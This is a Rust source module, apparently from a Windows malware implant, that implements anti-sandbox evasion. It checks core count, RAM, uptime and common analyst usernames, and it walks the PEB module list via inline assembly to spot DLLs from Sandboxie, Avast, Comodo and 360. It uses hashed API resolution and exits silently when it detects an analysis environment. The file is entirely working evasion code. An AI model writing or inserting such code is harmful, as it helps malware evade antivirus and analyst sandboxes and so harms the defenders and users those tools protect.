//! 反沙箱：从 CPU、内存、开机时长、用户名、已加载模块几个角度判断

use crate::sys;
use std::mem;

pub fn detected() -> bool {
    low_resources() || short_uptime() || sandbox_user() || sandbox_module()
}

/// 单核或内存太小
fn low_resources() -> bool {
    // 关键 API 解析失败时不要误判：桩函数会把结构体留成全 0，
    // 那样 number_of_processors=0 会被当成"单核沙箱"直接退出。
    if !crate::api::resolve(mh!("kernel32.dll"), fh!("GetSystemInfo")).is_some() {
        return false;
    }
    unsafe {
        let mut info: sys::SystemInfo = mem::zeroed();
        crate::dynapi::get_system_info()(&mut info);
        if info.number_of_processors < 2 {
            return true;
        }

        let mut status: sys::MemoryStatusEx = mem::zeroed();
        status.length = mem::size_of::<sys::MemoryStatusEx>() as u32;
        // 只有在 GetSystemInfo 确认可用时，内存检查才可信
        if crate::api::resolve(mh!("kernel32.dll"), fh!("GlobalMemoryStatusEx")).is_some()
            && crate::dynapi::global_memory_status_ex()(&mut status) != 0
            && status.total_phys < 2 * 1024 * 1024 * 1024
        {
            return true;
        }
    }
    false
}

/// 开机不足 10 分钟，典型沙箱特征
fn short_uptime() -> bool {
    let tick = unsafe { sys::GetTickCount64() };
    tick < 10 * 60 * 1000
}

/// 常见沙箱用户名
fn sandbox_user() -> bool {
    let mut buffer = vec![0u16; 260];
    let mut size = buffer.len() as u32;
    let ok = unsafe { crate::dynapi::get_user_name_w()(buffer.as_mut_ptr(), &mut size) };
    if ok == 0 {
        return false;
    }
    let user = String::from_utf16_lossy(&buffer[..size.saturating_sub(1) as usize]).to_lowercase();
    const NAMES: [&str; 10] = [
        "sandbox", "malware", "virus", "cuckoo", "analysis", "test", "wdagutilityaccount",
        "currentuser", "user", "admin",
    ];
    NAMES.iter().any(|name| user == *name)
}

/// 已加载模块里出现沙箱 / 分析工具
fn sandbox_module() -> bool {
    const MARKERS: [&str; 12] = [
        "sbiedll.dll",     // Sandboxie
        "dbghelp.dll",     // 调试
        "api_log.dll",     // 沙箱
        "dir_watch.dll",   // 沙箱
        "pstorec.dll",     // 部分分析环境
        "vmcheck.dll",     // 虚拟机检测
        "wpespy.dll",      // 沙箱
        "cmdvrt32.dll",    // Comodo
        "snxhk.dll",       // Avast
        "SxIn.dll",        // 360
        "SbieDll",         // Sandboxie 变体
        "hooknt.dll",      // API hook
    ];

    unsafe {
        let ldr = ldr_head();
        let Some(head) = ldr else {
            return false;
        };
        let mut entry = (*head).flink;
        while entry != head {
            let name = module_name(entry);
            if let Some(name) = name {
                let lower = name.to_lowercase();
                if MARKERS.iter().any(|marker| lower.contains(&marker.to_lowercase())) {
                    return true;
                }
            }
            entry = (*entry).flink;
        }
    }
    false
}

/// 取 PEB->Ldr->InLoadOrderModuleList 的头节点
unsafe fn ldr_head() -> Option<*mut LdrEntry> {
    let peb: *const u8;
    core::arch::asm!(
        "mov {}, gs:[0x60]",
        out(reg) peb,
        options(nostack, nomem, preserves_flags)
    );
    if peb.is_null() {
        return None;
    }
    let ldr = *(peb.add(0x18) as *const *const u8);
    if ldr.is_null() {
        return None;
    }
    Some(ldr.add(0x10) as *mut LdrEntry)
}

#[repr(C)]
struct LdrEntry {
    flink: *mut LdrEntry,
    blink: *mut LdrEntry,
}

unsafe fn module_name(entry: *mut LdrEntry) -> Option<String> {
    // BaseDllName 在 LDR_DATA_TABLE_ENTRY 里的偏移是 0x58（x64）
    let base_name = entry as *const u8;
    let length = *(base_name.add(0x58) as *const u16) as usize;
    let buffer = *(base_name.add(0x60) as *const *const u16);
    if buffer.is_null() || length == 0 {
        return None;
    }
    let units = length / 2;
    Some(String::from_utf16_lossy(std::slice::from_raw_parts(buffer, units)))
}

pub fn bail_if_sandbox() {
    if crate::config::ANTI_SANDBOX && detected() {
        std::process::exit(0);
    }
}

// 保留给将来的模块枚举用
#[allow(dead_code)]
fn probe_api() -> Option<usize> {
    crate::api::resolve(mh!("kernel32.dll"), fh!("LoadLibraryW"))
}
